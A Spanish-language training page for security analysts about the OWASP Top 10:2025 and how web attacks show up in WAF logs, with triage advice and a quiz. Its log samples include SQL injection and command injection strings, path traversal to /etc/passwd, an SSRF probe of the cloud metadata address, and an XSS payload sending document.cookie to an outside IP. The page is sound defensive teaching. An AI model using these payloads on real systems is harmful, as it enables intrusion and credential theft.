---
titulo: Ataques web y OWASP
resumen: Los ataques que verás en un WAF, cómo se leen en el registro y cómo se corrigen.
---
Como analista no necesitas explotar aplicaciones, pero sí **reconocer el intento, saber si funcionó** y explicarlo a desarrollo.

## OWASP Top 10:2025

La lista se renovó en 2025. Citar la versión actual suma puntos.

| Puesto | Categoría | Cambio frente a 2021 |
|---|---|---|
| A01 | Control de acceso roto | Sigue primero. Ahora incluye SSRF |
| A02 | Configuración de seguridad incorrecta | Sube del 5 |
| A03 | Fallas en la cadena de suministro de software | Nueva: amplía «componentes vulnerables» |
| A04 | Fallas criptográficas | Baja del 2 |
| A05 | Inyección | Baja del 3 |
| A06 | Diseño inseguro | Baja del 4 |
| A07 | Fallas de autenticación | Igual |
| A08 | Fallas de integridad de software o datos | Igual |
| A09 | Fallas de registro y alertas | Igual, ahora resalta las alertas |
| A10 | Mal manejo de condiciones excepcionales | Nueva |

## Cómo se ven en el registro

**Inyección SQL**: la entrada se mezcla con la consulta a la base de datos.

```log
GET /producto?id=1%27%20OR%20%271%27=%271 HTTP/1.1  200  48213
GET /producto?id=1+UNION+SELECT+user,pass+FROM+usuarios--  500  612
```
Pistas: comillas (`%27`), `OR 1=1`, `UNION SELECT`, `--`, `SLEEP(5)`. **Corrección**: consultas parametrizadas.

**XSS**: el sitio devuelve código que se ejecuta en el navegador de otra persona.

```log
GET /buscar?q=%3Cscript%3Efetch(%27//198.51.100.7/%27%2Bdocument.cookie)%3C/script%3E  200
```
Reflejado, almacenado o basado en DOM. **Corrección**: codificar la salida y usar CSP.

**Path traversal o LFI**: salirse de la carpeta permitida.

```log
GET /ver?archivo=../../../../etc/passwd  200  1874
GET /ver?archivo=..%2f..%2f..%2fwindows%2fwin.ini  403
```

**Inyección de comandos**: `; cat /etc/passwd`, `| whoami`, `$(id)`.

**SSRF**: obliga al servidor a pedir una URL interna. En la nube buscan `169.254.169.254`, donde están las credenciales temporales de la instancia.

**IDOR**: cambiar `factura=1001` por `1002` y ver la de otra persona. No deja un payload llamativo, solo una secuencia ordenada.

**Web shell**: un archivo subido que ejecuta órdenes. Pista fuerte: el proceso del servidor web (`w3wp.exe`, `nginx`, `php-fpm`) lanza `cmd.exe` o `sh` (T1505.003).

:::entrevista Recibes una alerta de inyección SQL del WAF. ¿Qué haces?
Primero, **¿la bloqueó o solo la detectó?** Si la bloqueó, reviso si la misma IP probó otras rutas y si alguna pasó. Si no, miro la **respuesta**: un 200 con un tamaño mucho mayor al normal sugiere que devolvió datos, y un 500 que la entrada llega a la base de datos.

Reviso el parámetro, la frecuencia, el User-Agent y si hay registros de la base de datos. Si hay indicios de éxito, escalo como **posible fuga de datos** y aviso al equipo de la aplicación. Si no los hay, documento, bloqueo la IP si corresponde y reporto el parámetro para que lo corrijan.
:::

:::ojo Un WAF no arregla la aplicación
Gana tiempo, pero se puede evadir. La corrección real está en el código.
:::

## CSRF en una línea

El sitio malicioso hace que **tu navegador**, con tu sesión abierta, envíe una acción sin que lo sepas. Se evita con tokens anti-CSRF y cookies `SameSite`.

:::practica Identifica el ataque
En [¿Qué ataque es?](#/practica/ataques) lees líneas de registro reales y decides qué está pasando.
:::

:::quiz
? ¿Qué categoría encabeza el OWASP Top 10:2025?
- Inyección
+ Control de acceso roto
- Fallas criptográficas
- Cadena de suministro
= Se mantiene en el primer lugar desde 2021.

? `GET /ver?archivo=../../../../etc/passwd` responde 200 con 1874 bytes. ¿Qué concluyes?
- El WAF lo bloqueó
- Es un XSS
+ Es un path traversal que probablemente funcionó
- Es tráfico normal
= El 200 y el tamaño sugieren que devolvió el archivo. Hay que confirmarlo y escalar.

? ¿Cuál es la corrección de fondo para la inyección SQL?
- Ocultar los errores
+ Usar consultas parametrizadas
- Cambiar el puerto de la base de datos
- Limitar la longitud del campo
= Separan el código de los datos, así la entrada nunca se interpreta como instrucción.

? En el EDR, `w3wp.exe` lanza `cmd.exe /c whoami`. ¿Qué sospechas?
- Una actualización de Windows
- Un escaneo de puertos
+ Una web shell en el servidor IIS
- Kerberoasting
= `w3wp.exe` es el proceso de IIS y no debería abrir una consola.

? ¿Qué busca un atacante que fuerza al servidor a pedir `http://169.254.169.254/`?
- La página de administración del router
+ Credenciales de la instancia en la nube mediante SSRF
- Una dirección APIPA libre
- El servidor DHCP
= Es el servicio de metadatos de los proveedores de nube.
:::
